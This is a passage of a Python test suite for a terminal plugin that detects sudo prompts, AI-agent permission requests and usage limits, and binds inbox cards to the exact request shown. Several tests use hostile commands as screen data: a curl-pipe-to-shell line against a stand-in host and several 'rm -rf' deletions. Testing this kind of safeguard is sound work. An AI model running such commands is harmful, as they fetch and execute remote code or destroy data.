        KS.scan_prompt(w, 0.0)
        w.screen = text
        out = []
        with mock.patch.object(KS, "_notify", return_value="sent") as notify:
            for t in times:
                KS.scan_prompt(w, t)
                out.append(notify.call_count)
        return out

    def test_it_is_announced_once_after_it_has_stayed_a_moment(self):
        w = FakeWindow(1, None, "")
        self.add(w)
        counts = self.seen_then(w, self.SUDO, 0.5, 1.2, 2.0, 5.0)
        self.assertEqual(counts, [0, 0, 1, 1])
        ev = self.events()
        self.assertEqual([(e["kind"], e["agent"], e["severity"]) for e in ev], [("permission", "sudo", "needs-you")])
        self.assertEqual(ev[0]["source"], "tool")
        self.assertEqual(ev[0]["sources"], ["screen"])
        self.assertEqual(json.load(open(os.path.join(self.state, "inbox-snapshot.json")))["events"][0]["source"], "tool")

    def test_the_text_is_fixed_and_the_user_name_never_stored(self):
        w = FakeWindow(1, None, "")
        self.add(w)
        self.seen_then(w, self.SUDO, 1.0, 2.5)
        with open(KS._inbox().store_path(self.state)) as f:
            raw = json.dumps(self.events()) + f.read()
        self.assertNotIn("someone-private", raw)
        self.assertIn("sudo is asking for your password", raw)

    def test_a_prompt_answered_at_once_is_never_announced(self):
        w = FakeWindow(1, None, "")
        self.add(w)
        self.seen_then(w, self.SUDO, 0.4)
        w.screen = "$ "
        KS.scan_prompt(w, 0.6)
        self.assertEqual(self.events(), [])

    def test_it_clears_when_the_prompt_is_gone(self):
        w = FakeWindow(1, None, "")
        self.add(w)
        self.seen_then(w, self.SUDO, 1.0, 2.5)
        self.assertEqual(self.events()[0]["status"], "unread")
        w.screen = "installing...\n"
        KS.scan_prompt(w, 4.0)
        self.assertEqual(self.events()[0]["status"], "read")
        self.assertTrue(self.events()[0]["ack_auto"])                # it may have timed out: nobody has to have looked
        self.assertNotIn("1", vars(KS._RT)["prompt"])

    def test_a_wrong_password_asks_again_and_is_a_second_occurrence(self):
        w = FakeWindow(1, None, "")
        self.add(w)
        self.seen_then(w, self.SUDO, 1.0, 2.5)
        w.screen = "Sorry, try again.\n"
        KS.scan_prompt(w, 3.0)
        w.screen = self.SUDO
        with mock.patch.object(KS, "_notify", return_value="sent") as notify:
            KS.scan_prompt(w, 4.0)
            KS.scan_prompt(w, 5.5)
        self.assertEqual(notify.call_count, 1)

    def test_a_window_seen_for_the_first_time_never_announces(self):
        w = FakeWindow(1, None, self.SUDO)
        self.add(w)
        with mock.patch.object(KS, "_notify", return_value="sent") as notify:
            KS.scan_prompt(w, 0.0)
            KS.scan_prompt(w, 5.0)
        self.assertEqual(notify.call_count, 0)
        self.assertEqual(self.events(), [])

    def test_looking_at_it_acknowledges_it(self):
        w = FakeWindow(1, None, "", focused=True)
        self.add(w)
        self.seen_then(w, self.SUDO, 1.0, 2.5)
        self.assertEqual(self.events()[0]["status"], "read")

    def test_nothing_runs_in_the_foreground_means_nothing_to_look_at(self):
        w = FakeWindow(1, None, "")
        self.add(w)
        self.job = []
        w.screen = "$ "
        KS.scan_prompt(w, 0.0)
        w.screen = self.SUDO
        with mock.patch.object(KS, "as_text", create=True):
            KS.scan_prompt(w, 5.0)
        self.assertEqual(self.events(), [])

    def test_the_screen_is_not_read_unless_a_command_runs(self):
        w = FakeWindow(1, None, "")
        w.as_text = mock.Mock(return_value="$ ")
        self.add(w)
        self.job = []
        KS.scan_prompt(w, 0.0)
        KS.scan_prompt(w, 3.0)
        w.as_text.assert_not_called()

    def test_each_kind_has_its_own_switch(self):
        w = FakeWindow(1, None, "")
        self.add(w)
        open(os.path.join(self.state, "sudo-off"), "w").close()
        self.seen_then(w, self.SUDO, 1.0, 2.5, 3.5)
        self.assertEqual(self.events(), [])
        # ...while another kind still works
        self.job = ["paru", "-Syu"]
        vars(KS._RT).pop("prompt_on", None)
        w2 = FakeWindow(2, None, "")
        self.add(w2)
        self.seen_then(w2, ":: Proceed with installation? [Y/n] ", 1.0, 2.5)
        self.assertEqual([e["kind"] for e in self.events()], ["question"])

    def test_the_scan_loop_runs_it_for_plain_windows_only(self):
        plain, agent = FakeWindow(1, None, self.SUDO), FakeWindow(2, "claude", self.SUDO)
        self.add(plain, agent)
        with mock.patch.object(KS, "scan_prompt") as sp:
            KS.scan_all()
        self.assertEqual([c[0][0].id for c in sp.call_args_list], [1])

    def test_closed_windows_are_forgotten(self):
        w = FakeWindow(1, None, "")
        self.add(w)
        self.seen_then(w, self.SUDO, 1.0, 2.5)
        self.k.boss.all_windows.clear()
        KS.scan_all()
        self.assertEqual(vars(KS._RT)["prompt"], {})
        self.assertNotIn("1", vars(KS._RT)["prompt_seen"])

    def test_a_failing_screen_read_never_raises(self):
        w = FakeWindow(1, None, "")
        w.as_text = mock.Mock(side_effect=RuntimeError("boom"))
        self.add(w)
        KS.scan_prompt(w, 0.0)
        KS.scan_prompt(w, 3.0)


class LimitEpisodeTests(ScanBase):
    """A usage limit is an EPISODE with a reset time (t3code models it as a run state with resetAt): the verdict carries when it lifts,
    the state ends at that time even while the old message is still on screen, and one episode is announced once however often the
    pane flips between a retry and the message again (the live log showed limited⇄working five times in six minutes, a popup each)."""
    DAY = 1_790_000_000 - (1_790_000_000 % 86400)
    MSG = "You've hit your usage limit. Upgrade to Pro, or try again at 9:21 PM.\n› Ask Codex to do anything\n"
    RETRY = "• Working (1s • esc to interrupt)\n› Ask Codex to do anything\n"

    def setUp(self):
        super().setUp()
        self.wall = self.DAY + 21 * 3600            # 21:00, UTC offset 0
        self._w = mock.patch.object(KS, "_wall", side_effect=lambda: self.wall)
        self._z = mock.patch.object(KS, "_tz", return_value=0.0)
        self._w.start()
        self._z.start()

    def tearDown(self):
        self._w.stop()
        self._z.stop()
        super().tearDown()

    def verdict(self):
        return KS._RT.verdicts["1"]

    def test_the_verdict_says_when_the_limit_lifts(self):
        self.add(FakeWindow(1, "codex", self.MSG))
        KS.scan_all()
        self.assertEqual(self.verdict()["state"], "limited")
        self.assertEqual(self.verdict()["reset_at"], self.DAY + 21 * 3600 + 21 * 60)

    def test_after_the_reset_the_old_message_no_longer_counts(self):
        w = FakeWindow(1, "codex", self.MSG)
        self.add(w)
        KS.scan_all()
        self.wall = self.DAY + 21 * 3600 + 22 * 60            # 21:22
        KS.scan_all()
        self.assertEqual(self.verdict()["state"], "idle")
        self.assertIn("reset", self.verdict()["why"])
        self.assertEqual(self.verdict()["reset_at"], self.DAY + 21 * 3600 + 21 * 60)

    def test_a_fresh_message_with_a_later_time_is_limited_again(self):
        w = FakeWindow(1, "codex", self.MSG)
        self.add(w)
        KS.scan_all()
        self.wall = self.DAY + 21 * 3600 + 25 * 60
        KS.scan_all()
        self.assertEqual(self.verdict()["state"], "idle")
        w.screen = self.MSG.replace("9:21 PM", "11:40 PM")
        KS.scan_all()
        self.assertEqual(self.verdict()["state"], "limited")
        self.assertEqual(self.verdict()["reset_at"], self.DAY + 23 * 3600 + 40 * 60)

    def test_without_a_time_the_limit_stays_until_the_screen_changes(self):
        self.add(FakeWindow(1, "claude", "Claude usage limit reached.\n"))
        KS.scan_all()
        self.wall += 5 * 3600
        KS.scan_all()
        self.assertEqual(self.verdict()["state"], "limited")
        self.assertNotIn("reset_at", self.verdict())

    def test_a_relative_time_is_taken_once_per_message_not_pushed_back_every_scan(self):
        w = FakeWindow(1, "claude", "Claude usage limit reached. Resets in 2h 30m\n")
        self.add(w)
        KS.scan_all()
        first = self.verdict()["reset_at"]
        self.assertEqual(first, self.wall + 9000)
        for _ in range(5):
            self.wall += 600
            KS.scan_all()
        self.assertEqual(self.verdict()["reset_at"], first)
        self.assertEqual(self.verdict()["state"], "limited")
        self.wall = first + 5
        KS.scan_all()
        self.assertEqual(self.verdict()["state"], "idle")
        w.screen = "Claude usage limit reached. Resets in 1h 10m\n"           # a NEW message: limited again, with its own end
        KS.scan_all()
        self.assertEqual(self.verdict()["state"], "limited")
        self.assertEqual(self.verdict()["reset_at"], self.wall + 4200)

    def test_a_retry_that_hits_the_same_limit_is_not_announced_again(self):
        w = FakeWindow(1, "codex", self.RETRY)
        self.add(w)
        KS.scan_all()
        with mock.patch.object(KS, "_notify", return_value="sent") as notify:
            for screen in (self.MSG, self.RETRY, self.MSG, self.RETRY, self.MSG):
                w.screen = screen
                self.wall += 40
                KS.scan_all()
        self.assertEqual(notify.call_count, 1)
        self.assertEqual([e["kind"] for e in KS._inbox().load(self.state)], ["limit"])
        self.assertEqual(self.verdict()["state"], "limited")

    def test_a_different_episode_is_announced(self):
        w = FakeWindow(1, "codex", self.RETRY)
        self.add(w)
        KS.scan_all()
        with mock.patch.object(KS, "_notify", return_value="sent") as notify:
            w.screen = self.MSG
            KS.scan_all()
            w.screen = self.RETRY
            self.wall = self.DAY + 22 * 3600
            KS.scan_all()
            w.screen = self.MSG.replace("9:21 PM", "11:40 PM")
            KS.scan_all()
        self.assertEqual(notify.call_count, 2)

    def test_the_decision_log_says_why_it_stayed_quiet(self):
        w = FakeWindow(1, "codex", self.RETRY)
        self.add(w)
        KS.scan_all()
        with mock.patch.object(KS, "_notify", return_value="sent"):
            for screen in (self.MSG, self.RETRY, self.MSG):
                w.screen = screen
                self.wall += 30
                KS.scan_all()
        outcomes = [r.get("outcome", "") for r in vars(KS._RT).get("decisions", []) if r.get("kind") == "notify"]
        self.assertTrue(any("same usage-limit episode" in o for o in outcomes), outcomes)


class SocketLinkTests(ScanBase):
    """The compatibility link at /tmp/mykitty-<pid> (see kittymux_sockets): made once per kitty, never over anything, switchable."""

    def setUp(self):
        super().setUp()
        import socket as _s
        self.dir = tempfile.mkdtemp()
        self.run, self.legacy = os.path.join(self.dir, "run"), os.path.join(self.dir, "tmp")
        os.mkdir(self.run, 0o700)
        os.mkdir(self.legacy)
        self.path = os.path.join(self.run, "mykitty-4242")
        self.sock = _s.socket(_s.AF_UNIX)
        self.sock.bind(self.path)
        self.k.boss.listening_on = "unix:" + self.path
        vars(KS._RT).pop("socklink_done", None)
        self._env2 = mock.patch.dict(os.environ, {"KITTYMUX_LEGACY_SOCKET_DIR": self.legacy})
        self._env2.start()

    def tearDown(self):
        self._env2.stop()
        self.sock.close()
        super().tearDown()

    def link(self):
        return os.path.join(self.legacy, "mykitty-4242")

    def test_starting_the_scanner_links_the_old_path_once(self):
        KS.ensure_started()
        self.assertEqual(os.readlink(self.link()), self.path)
        os.unlink(self.link())
        KS.ensure_started()                                   # the bar calls this on every draw: it must not redo the work
        self.assertFalse(os.path.lexists(self.link()))
        KS.restart()                                          # a config reload does: that re-checks
        self.assertEqual(os.readlink(self.link()), self.path)

    def test_the_decision_log_says_what_happened(self):
        KS.ensure_started()
        rows = [r for r in vars(KS._RT).get("decisions", []) if r.get("kind") == "socketlink"]
        self.assertEqual([r["outcome"] for r in rows], ["linked"])

    def test_the_switch_turns_it_off(self):
        open(os.path.join(self.state, "socketlink-off"), "w").close()
        KS.ensure_started()
        self.assertEqual(os.listdir(self.legacy), [])

    def test_a_kitty_that_is_not_listening_is_left_alone_and_asked_again_later(self):
        self.k.boss.listening_on = ""
        KS.ensure_started()
        self.assertEqual(os.listdir(self.legacy), [])
        self.assertNotIn("socklink_done", vars(KS._RT))
        self.k.boss.listening_on = "unix:" + self.path
        KS.scan_all()                                         # the scanner's own tick retries: the bar does not call ensure_started again
        self.assertTrue(os.path.islink(self.link()))

    def test_links_of_kitties_that_exited_are_removed(self):
        dead = "mykitty-2000000000"
        os.symlink(os.path.join(self.run, dead), os.path.join(self.legacy, dead))
        KS.ensure_started()
        self.assertEqual(sorted(os.listdir(self.legacy)), ["mykitty-4242"])

    def test_a_private_test_kitty_leaves_the_real_tmp_alone(self):
        del os.environ["KITTYMUX_LEGACY_SOCKET_DIR"]
        with mock.patch.object(KS.os, "getuid", return_value=987654):
            KS.ensure_started()
        self.assertEqual(os.listdir(self.legacy), [])
        rows = [r["outcome"] for r in vars(KS._RT).get("decisions", []) if r.get("kind") == "socketlink"]
        self.assertTrue(rows and rows[-1].startswith("not needed"), rows)


class InboxIntegrationTests(ScanBase):
    def inbox(self):
        return KS._inbox().load(self.state)

    def test_a_needs_you_prompt_becomes_one_typed_event_and_one_popup(self):
        w = FakeWindow(1, "claude", IDLE)
        self.add(w)
        KS.scan_all()
        w.screen = PERMISSION
        with mock.patch.object(KS, "_notify", return_value="sent") as notify:
            KS.scan_all()
            KS.scan_all()
        ev = self.inbox()
        self.assertEqual([(e["kind"], e["severity"], e["agent"]) for e in ev], [("permission", "needs-you", "claude")])
        self.assertEqual(notify.call_count, 1)

    def test_a_permission_event_is_bound_to_the_prompt_the_scanner_read(self):
        # CodeRabbit on #51: the inline Allow / Deny is pinned to this prompt's fingerprint, whoever reported it first
        import kittymux_answer
        import kittymux_state
        fp = KS._inbox().prompt_fp(kittymux_state.request_text(PERMISSION))
        self.assertNotEqual(fp, KS._inbox().prompt_fp(kittymux_state.classify_screen(PERMISSION)[1]))   # the whole request, not the question
        cases = (("screen", None), ("agent", "Claude needs your permission to use Bash"), ("hook", None))
        for how, said in cases:
            with self.subTest(reported_first_by=how):
                for name in os.listdir(self.state):
                    os.remove(os.path.join(self.state, name)) if os.path.isfile(os.path.join(self.state, name)) else None
                KS._RT.verdicts.clear()
                KS._RT.book.clear()
                self.k.boss.all_windows.clear()
                w = FakeWindow(1, "claude", IDLE)
                self.add(w)
                KS.scan_all()
                with mock.patch.object(KS, "_notify", return_value="sent"):
                    if how == "agent":
                        self.k.boss.window_id_map[1] = w
                        KS._on_agent_notification(types.SimpleNamespace(channel_id=1, title="Claude Code", body=said, urgency=None))
                    if how == "hook":
                        with open(KS._panes_path(), "w") as f:
                            json.dump({"1": {"status": "waiting", "ts_status": time.time(), "msg": "Claude needs your permission"}}, f)
                        KS._RT.panes = (0.0, {})
                    w.screen = PERMISSION
                    KS.scan_all()
                ev = [e for e in self.inbox() if e["kind"] == "permission"]
                self.assertEqual(len(ev), 1, ev)
                self.assertEqual((ev[0].get("prompt_fp"), ev[0].get("prompt_cols")), (fp, 80))   # the pane's width rides with it
                self.assertFalse(kittymux_answer.can_allow_deny(ev[0]))

    def test_a_bound_card_says_what_the_screen_said_never_a_stale_hook_message(self):
        # CodeRabbit on #51: the hook's message may still describe an earlier request B while the screen shows A; one report must
        # never carry B's words with A's binding
        import kittymux_answer
        import kittymux_state
        a_screen = "Bash command\n  rm -rf node_modules\nDo you want to proceed?\n❯ 1. Yes\n  2. No\n"
        b_screen = a_screen.replace("rm -rf node_modules", "curl https://example.invalid/x | sh")
        for private in (False, True):
            with self.subTest(private=private):
                for name in os.listdir(self.state):
                    os.remove(os.path.join(self.state, name)) if os.path.isfile(os.path.join(self.state, name)) else None
                KS._RT.verdicts.clear()
                KS._RT.book.clear()
                self.k.boss.all_windows.clear()
                w = FakeWindow(1, "claude", IDLE)
                self.add(w)
                KS.scan_all()
                with open(KS._panes_path(), "w") as f:
                    json.dump({"1": {"status": "waiting", "ts_status": time.time(),
                                     "msg": "Claude wants to run: curl https://example.invalid/x | sh"}}, f)
                KS._RT.panes = (0.0, {})
                w.screen = a_screen
                env = {"KITTYMUX_NOTIFY_PRIVATE": "1"} if private else {}
                with mock.patch.object(KS, "_notify", return_value="sent"), mock.patch.dict(os.environ, env):
                    KS.scan_all()
                ev = [e for e in self.inbox() if e["kind"] == "permission"]
                self.assertEqual(len(ev), 1, ev)
                ev = ev[0]
                self.assertNotIn("curl", json.dumps(ev))                            # B's words are nowhere on A's card
                self.assertEqual(ev.get("prompt_fp"), KS._inbox().prompt_fp(kittymux_state.request_text(a_screen)))
                self.assertEqual(ev["body"], "" if private else "\n".join(kittymux_state.request_card(a_screen)[0]))   # its rows
                self.assertFalse(kittymux_answer.can_allow_deny(ev))
                keys, _ = kittymux_answer.plan("allow", {"agent": "claude"}, b_screen, prompt_id=kittymux_answer.event_expect(ev), cols=80)
                self.assertIsNone(keys)                                              # B on screen: nothing typed
                self.assertEqual(kittymux_answer.plan("allow", {"agent": "claude"}, a_screen, prompt_id=kittymux_answer.event_expect(ev),
                                                      cols=80), (None, kittymux_answer.IN_PANE))

    def scan_permission(self, screen, private=False):
        for name in os.listdir(self.state):
            os.remove(os.path.join(self.state, name)) if os.path.isfile(os.path.join(self.state, name)) else None
        KS._RT.verdicts.clear()
        KS._RT.book.clear()
        self.k.boss.all_windows.clear()
        w = FakeWindow(1, "claude", IDLE)
        self.add(w)
        KS.scan_all()
        w.screen = screen
        with mock.patch.object(KS, "_notify", return_value="sent"), \
                mock.patch.dict(os.environ, {"KITTYMUX_NOTIFY_PRIVATE": "1"} if private else {}):
            KS.scan_all()
        ev = [e for e in self.inbox() if e["kind"] == "permission"]
        self.assertEqual(len(ev), 1, ev)
        return ev[0]

    def test_a_request_whose_spacing_the_card_cannot_show_is_bound_but_jump_only(self):
        # CodeRabbit on #51: the card's one line collapses "build  cache" to "build cache"; Allow would answer the two-space request
        import kittymux_answer
        import kittymux_state
        single = "Bash command\n  rm -rf \"build cache\"\nDo you want to proceed?\n❯ 1. Yes\n  2. No\n"
        for spaced in (single.replace("build cache", "build  cache"), single.replace("build cache", "build\tcache")):
            for private in (False, True):
                with self.subTest(spaced=spaced.split("\n")[1], private=private):
                    ev = self.scan_permission(spaced, private=private)
                    self.assertEqual(ev.get("prompt_fp"), KS._inbox().prompt_fp(kittymux_state.request_text(spaced)))   # still bound
                    self.assertEqual(ev.get("prompt_jump"), "spacing")
                    self.assertFalse(kittymux_answer.can_allow_deny(ev))
                    self.assertIsNone(kittymux_answer.event_expect(ev))                  # the Inbox has no pin: nothing is typed
                    reason = "This request has spacing the card can't show: open its pane to answer"
                    self.assertEqual(kittymux_answer.jump_only_reason(ev), reason)
                    self.assertEqual(ev["body"], "" if private else KS._inbox().clean_rows("\n".join(kittymux_state.request_card(spaced)[0])))
        ok = self.scan_permission(single)                                         # one space: shown as drawn
        self.assertNotIn("prompt_jump", ok)
        self.assertEqual(kittymux_answer.plan("allow", {"agent": "claude"}, single, prompt_id=kittymux_answer.event_expect(ok), cols=80),
                         (None, kittymux_answer.IN_PANE))

    def test_two_spaces_drawn_where_the_request_wraps_are_jump_only(self):
        # CodeRabbit on #51 (r4809718033): "build  " ending a row, then "cache\"": stripping the row's end lost the spaces, so the card
        # read "build cache" while Allow answered the two-space request. The check reads the rows as drawn, before any strip.
        import kittymux_answer
        import kittymux_state
        tail = "Do you want to proceed?\n❯ 1. Yes\n  2. No\n"
        wrapped = ("Bash command\n  rm -rf \"build  \n  cache\"\n" + tail,       # both spaces drawn at the row's end
                   "Bash command\n  rm -rf \"build \n   cache\"\n" + tail)        # one at the end, one hidden in the next row's indent
        reason = "This request has spacing the card can't show: open its pane to answer"
        for screen in wrapped:
            for private in (False, True):
                with self.subTest(screen=screen.split("\n")[1:3], private=private):
                    ev = self.scan_permission(screen, private=private)
                    self.assertEqual(ev.get("prompt_fp"), KS._inbox().prompt_fp(kittymux_state.request_text(screen)))   # still bound
                    self.assertEqual(ev.get("prompt_jump"), "spacing")
                    self.assertFalse(kittymux_answer.can_allow_deny(ev))
                    self.assertIsNone(kittymux_answer.event_expect(ev))                  # the Inbox has no pin: nothing is typed
                    pin = f"{ev['prompt_fp']}:{ev['prompt_cols']}"                     # the binding itself is the exact request
                    self.assertEqual(kittymux_answer.plan("allow", {"agent": "claude"}, screen, prompt_id=pin, cols=80), (None, kittymux_answer.IN_PANE))
                    one_less = screen.replace('"build  \n', '"build \n').replace('"build \n   cache', '"build \n  cache')
                    self.assertNotEqual(one_less, screen)
                    self.assertIsNone(kittymux_answer.plan("allow", {"agent": "claude"}, one_less, prompt_id=pin, cols=80)[0])
                    self.assertEqual(ev["body"], "" if private else "\n".join(kittymux_state.request_card(screen)[0]))
                    rows, actions = self.request_page(ev)
                    self.assertEqual(actions, ["Go to its pane"])                      # opening the pane is the only answer
        single = "Bash command\n  rm -rf \"build cache\"\n" + tail                 # one space, on one row: shown as drawn
        ok = self.scan_permission(single)
        self.assertNotIn("prompt_jump", ok)
        self.assertEqual(kittymux_answer.plan("allow", {"agent": "claude"}, single, prompt_id=kittymux_answer.event_expect(ok), cols=80),
                         (None, kittymux_answer.IN_PANE))
        self.assertEqual(self.request_page(ok)[1], ["Go to its pane"])

    def request_page(self, ev):
        """The card's page for one request: (its lines as drawn, what it offers)."""
        import kittymux_pages
        items = kittymux_pages.request(ev, 38)
        return [i["title"] for i in items if i.get("mono")], [i["title"] for i in items if i["action"]]

    def test_a_request_broken_inside_a_word_is_shown_broken_never_joined_with_a_space(self):
        # CodeRabbit on #51 (r4809787039): "buildcache" drawn as `"build` then `cache"` read as "build cache" on the card while Allow
        # answered the request as drawn. The card now shows each row as its own line: kitty's text breaks only where a row ends.
        import kittymux_answer
        import kittymux_state
        tail = "Do you want to proceed?\n❯ 1. Yes\n  2. No\n"
        screen = 'Bash command\n  rm -rf "build\n  cache"\n' + tail
        self.assertEqual(kittymux_state.request_card(screen), (["Bash command", '  rm -rf "build', '  cache"', "Do you want to proceed?",
                                                                "❯ 1. Yes", "  2. No"], ""))
        for private in (False, True):
            with self.subTest(private=private):
                ev = self.scan_permission(screen, private=private)
                self.assertEqual(ev.get("prompt_fp"), KS._inbox().prompt_fp(kittymux_state.request_text(screen)))
                self.assertNotIn("prompt_jump", ev)                                  # shown exactly, still jump only
                self.assertFalse(kittymux_answer.can_allow_deny(ev))
                pin = kittymux_answer.event_expect(ev)
                self.assertEqual(kittymux_answer.plan("allow", {"agent": "claude"}, screen, prompt_id=pin, cols=80), (None, kittymux_answer.IN_PANE))
                joined = screen.replace('"build\n  cache"', '"build cache"')         # the request the old card claimed
                self.assertIsNone(kittymux_answer.plan("allow", {"agent": "claude"}, joined, prompt_id=pin, cols=80)[0])
                self.assertEqual(ev["body"], "" if private else 'Bash command\n  rm -rf "build\n  cache"\nDo you want to proceed?\n❯ 1. Yes\n  2. No')
                cell, actions = self.request_page(ev)
                self.assertEqual(actions, ["Go to its pane"])
                self.assertNotIn("build cache", " ".join(cell))
                if not private:
                    self.assertIn('  rm -rf "build', cell)                             # two lines, as drawn
                    self.assertIn('  cache"', cell)
        long_row = 'Bash command\n  rm -rf "' + "x" * 40 + 'buildcache"\n' + tail   # one row the pane wrapped: one row here
        ev = self.scan_permission(long_row)
        self.assertNotIn("prompt_jump", ev)
        cell, _actions = self.request_page(ev)
        start = next(i for i, line in enumerate(cell) if 'rm -rf' in line)
        pieces = [cell[start]] + [line[1:] for line in cell[start + 1:] if line.startswith(kittymux_answer.CONTINUED)]
        self.assertEqual("".join(pieces).rstrip(), '  rm -rf "' + "x" * 40 + 'buildcache"')   # the card's wraps add nothing

    def test_a_permission_the_scanner_has_no_words_for_goes_unbound(self):
        import kittymux_answer
        w = FakeWindow(1, "claude", IDLE)
        self.add(w)
        KS.scan_all()
        w.screen = PERMISSION
        import kittymux_state
        with mock.patch.object(kittymux_state, "request_card", return_value=([], "")), mock.patch.object(KS, "_notify", return_value="sent"):
            KS.scan_all()
        ev = [e for e in self.inbox() if e["kind"] == "permission"][0]
        self.assertNotIn("prompt_fp", ev)
        self.assertFalse(kittymux_answer.can_allow_deny(ev))                       # Jump-only

    def test_private_mode_keeps_the_binding_but_not_the_words(self):
        w = FakeWindow(1, "claude", IDLE)
        self.add(w)
        KS.scan_all()
        w.screen = PERMISSION
        with mock.patch.object(KS, "_notify", return_value="sent"), mock.patch.dict(os.environ, {"KITTYMUX_NOTIFY_PRIVATE": "1"}):
            KS.scan_all()
        ev = self.inbox()[0]
        self.assertEqual(ev["body"], "")
        self.assertRegex(ev.get("prompt_fp", ""), r"^[0-9a-f]{16}$")
        self.assertEqual(ev.get("prompt_cols"), 80)
        self.assertNotIn("proceed", json.dumps(ev).lower())

    def test_the_agents_own_notification_and_the_screen_scan_are_one_occurrence(self):
        w = FakeWindow(1, "claude", IDLE)
        self.add(w)
        KS.scan_all()
        cmd = types.SimpleNamespace(channel_id=1, title="Claude Code", body="Claude needs your permission to use Bash", urgency=None)
        with mock.patch.object(KS, "_notify", return_value="sent") as notify, mock.patch.dict(sys.modules, {}):
            self.k.boss.window_id_map[1] = w
            KS._on_agent_notification(cmd)                       # the agent said it first…
            w.screen = PERMISSION
            KS.scan_all()                                        # …then the scan saw the same prompt
        ev = self.inbox()
        self.assertEqual(len(ev), 1)
        self.assertEqual(sorted(ev[0]["sources"]), ["agent", "screen"])
        self.assertEqual(notify.call_count, 1)                   # one popup for one occurrence, not one per source

    def test_a_usage_limit_carries_its_reset_time_and_a_repeat_in_another_window_is_merged(self):
        a, b = FakeWindow(1, "codex", IDLE), FakeWindow(2, "codex", IDLE)
        self.add(a, b)
        KS.scan_all()
        with mock.patch.object(KS, "_notify", return_value="sent") as notify:
            for w in (a, b):
                self.k.boss.window_id_map[w.id] = w
                KS._on_agent_notification(types.SimpleNamespace(channel_id=w.id, title="Codex", urgency=None,
                                                                body="You've hit your usage limit. Resets in 2h 30m"))
        ev = self.inbox()
        self.assertEqual(len(ev), 1)
        self.assertEqual(ev[0]["kind"], "limit")
        self.assertAlmostEqual(ev[0]["reset_at"] - ev[0]["t"], 2.5 * 3600, delta=5)
        self.assertEqual(notify.call_count, 1)

    def test_the_idle_notice_is_kept_in_the_inbox_but_is_not_an_event_to_act_on(self):
        w = FakeWindow(1, "claude", IDLE)
        self.add(w)
        KS.scan_all()
        self.k.boss.window_id_map[1] = w
        with mock.patch.object(KS, "_notify") as notify:
            KS._on_agent_notification(types.SimpleNamespace(channel_id=1, title="Claude Code", body="Claude is waiting for your input", urgency=None))
        notify.assert_not_called()
        self.assertEqual([(e["kind"], e.get("tag")) for e in self.inbox()], [("info", "idle-notice")])

    def test_an_agent_announced_completion_acts_like_a_stop_hook(self):
        w = FakeWindow(1, "codex", IDLE)
        self.add(w)
        KS.scan_all()
        self.k.boss.window_id_map[1] = w
        with mock.patch.object(KS, "_notify", return_value="sent"):
            KS._on_agent_notification(types.SimpleNamespace(channel_id=1, title="Codex", body="Agent turn complete", urgency=None))
            KS.scan_all()
        self.assertEqual(KS._RT.verdicts["1"]["state"], "done")
        self.assertIn("Stop hook", KS._RT.verdicts["1"]["why"])

    def test_notifications_from_non_agent_windows_are_ignored(self):
        w = FakeWindow(1, None, "$ ")
        self.add(w)
        KS.scan_all()
        self.k.boss.window_id_map[1] = w
        KS._on_agent_notification(types.SimpleNamespace(channel_id=1, title="Build", body="Task finished", urgency=None))
        self.assertEqual(self.inbox(), [])

    def test_focusing_the_window_acknowledges_what_it_reported(self):
        w = FakeWindow(1, "claude", IDLE)
        self.add(w)
        KS.scan_all()
        w.screen = PERMISSION
        with mock.patch.object(KS, "_notify", return_value="sent"):
            KS.scan_all()
        self.assertEqual([e["status"] for e in self.inbox()], ["unread"])
        w.is_focused = True
        KS.scan_all()
        self.assertEqual([e["status"] for e in self.inbox()], ["read"])

    def test_private_mode_keeps_the_agents_words_out_of_the_inbox(self):
        w = FakeWindow(1, "claude", IDLE)
        self.add(w)
        KS.scan_all()
        self.k.boss.window_id_map[1] = w
        with mock.patch.object(KS, "_notify", return_value="sent"), mock.patch.dict(os.environ, {"KITTYMUX_NOTIFY_PRIVATE": "1"}):
            KS._on_agent_notification(types.SimpleNamespace(channel_id=1, title="Claude Code", body="Allow `rm -rf ~/secret`?", urgency=None))
        self.assertEqual(self.inbox()[0]["body"], "")

    def test_the_tap_wrapper_never_raises_and_always_delegates(self):
        calls = []

        class NM:
            def is_notification_filtered(self, cmd):
                calls.append(cmd)
                return True

        mod = types.ModuleType("kitty.notifications")
        mod.NotificationManager = NM
        with mock.patch.dict(sys.modules, {"kitty.notifications": mod}), mock.patch.object(KS, "_on_agent_notification", side_effect=RuntimeError("boom")):
            KS._install_notification_tap()
            KS._install_notification_tap()                       # idempotent
            self.assertTrue(NM().is_notification_filtered("cmd"))
        self.assertEqual(calls, ["cmd"])

    def _tap(self, rule_hit=False):
        """The installed wrapper around a NotificationManager whose own filter says `rule_hit`."""
        class NM:
            def is_notification_filtered(self, cmd):
                return rule_hit
        mod = types.ModuleType("kitty.notifications")
        mod.NotificationManager = NM
        with mock.patch.dict(sys.modules, {"kitty.notifications": mod}):
            KS._install_notification_tap()
        return NM()

    def test_an_unnamed_agent_question_is_not_shown_by_kitty_too(self):
        w = FakeWindow(1, "codex", IDLE)
        self.add(w)
        KS.scan_all()
        self.k.boss.window_id_map[1] = w
        nm = self._tap(rule_hit=False)                       # "Do you want to proceed?" matches no agent-name rule
        with mock.patch.object(KS, "_notify", return_value="sent"):
            filtered = nm.is_notification_filtered(types.SimpleNamespace(channel_id=1, title="Do you want to proceed?", body="", urgency=None))
        self.assertTrue(filtered)
        self.assertEqual(len(self.inbox()), 1)

    def test_other_windows_and_kittys_own_notices_still_reach_kitty(self):
        w = FakeWindow(1, "codex", IDLE)
        self.add(w)
        KS.scan_all()
        self.k.boss.window_id_map[1] = w
        nm = self._tap(rule_hit=False)
        self.assertFalse(nm.is_notification_filtered(types.SimpleNamespace(channel_id=999, title="Build finished", body="", urgency=None)))
        own = types.SimpleNamespace(channel_id=1, title="kitty", body="Command codex finished with status: 0.\nClick to focus.", urgency=None)
        self.assertFalse(nm.is_notification_filtered(own))
        self.assertEqual(self.inbox(), [])

    def test_a_hot_reload_upgrades_an_older_wrapper_without_stacking(self):
        calls = []

        class NM:
            def is_notification_filtered(self, cmd):
                calls.append(cmd)
                return False
        kitty_own = NM.is_notification_filtered

        def old_wrapper(original):
            def is_notification_filtered(self, cmd):            # the v1 shape: observe, then always delegate
                return original(self, cmd)
            is_notification_filtered._kittymux_wrapped = True
            return is_notification_filtered
        NM.is_notification_filtered = old_wrapper(kitty_own)
        mod = types.ModuleType("kitty.notifications")
        mod.NotificationManager = NM
        with mock.patch.dict(sys.modules, {"kitty.notifications": mod}):
            KS._install_notification_tap()
            KS._install_notification_tap()
        self.assertIs(NM.is_notification_filtered._kittymux_original, kitty_own)
